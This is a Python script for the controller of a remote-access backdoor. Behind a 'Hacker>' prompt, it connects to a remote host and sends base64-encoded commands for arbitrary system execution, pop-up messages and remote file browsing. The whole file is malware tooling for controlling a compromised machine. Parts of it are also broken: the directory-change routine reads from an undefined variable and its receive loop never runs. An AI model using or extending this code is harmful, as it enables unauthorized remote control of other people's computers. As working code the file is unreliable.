import socket,base64,os
ok=True
print('Welcome to Hacker!')
while True:
	rcmd=input('Hacker>')
	tcmd=rcmd.split(' ')
	if tcmd[0]=='exit':
		exit()
	elif tcmd[0]=='connect':
		if len(tcmd)>=3:
			addr=tcmd[1]
			try:
				port=int(tcmd[2])
				ok=True
			except:
				print('Error port')
		else:
			print('Usage: connect addr port')
		if ok:
			ok=False
			try:
				print('Connecting...',end='')
				s=socket.socket()
				s.connect((addr,port))
				print('OK\nStart Shell...')
				while True:
					ncmd=input('Hacker '+addr+':'+str(port)+'>')
					mcmd=ncmd.split(' ',1)
					if ncmd=='exit':
						print('Stopping...',end='')
						s.sendall(base64.b64encode('exit'.encode('utf-8')))
						s.close()
						print('OK')
						break
					elif ncmd=='close':
						print('Stopping...',end='')
						s.sendall(base64.b64encode('close'.encode('utf-8')))
						s.close()
						print('OK')
						break
					elif mcmd[0]=='execute':
						s.sendall(base64.b64encode(('system$'+(' '.join(mcmd[1:]))).encode('utf-8')))
						s.recv(128)
					elif mcmd[0]=='msg':
						s.sendall(base64.b64encode(('msg$'+(' '.join(mcmd[1:]))).encode('utf-8')))
						s.recv(128)
					elif mcmd[0]=='file':
						try:
							ncmd=''
							mcmd=[]
							tbuf=b''
							buf=b''
							print("Into file mode...",end='')
							s.sendall(base64.b64encode(b"file"))
							tbuf=s.recv(1)
							try:
								while tbuf:
									buf+=tbuf
									s.settimeout(0.5)
									tbuf=s.recv(1)
									s.settimeout(None)
							except socket.timeout:s.settimeout(None)
							except ConnectionResetError:break
							buf=buf.decode("utf-8")
							buf=buf.split("$",1)
							rpwd=buf[1]
							lpwd=os.getcwd()
							print("OK")
							print("Starting Shell..")
							while True:
								print('Hacker '+addr+':'+str(port)+':'+rpwd)
								ncmd=input(">")
								mcmd=ncmd.split(' ',1)
								if ncmd=="exit":
									s.sendall(b"exit")
								elif mcmd[0]=="cd":
									s.sendall(b"chdir$"+mcmd[1].encode("utf-8"))
									tbuf=b''
									buf=b''
									try:
										while tbuf:
											buf+=tbuf
											s.settimeout(0.5)
											tbuf=a.recv(1)
											s.settimeout(None)
									except socket.timeout:s.settimeout(None)
									except ConnectionResetError:break
									buf=buf.decode("utf-8")
									buf=buf.split("$",1)
									print(buf)
									rpwd=buf[1]
								ncmd=""
								mcmd=[]
						except:raise
					else:
						if not ncmd=='':print("Error command")
						else:pass
			except:
				print('Fail')
				try:
					s.close()
				except:pass
				raise
	else:
		if not rcmd=='':print("Error command")
		else:pass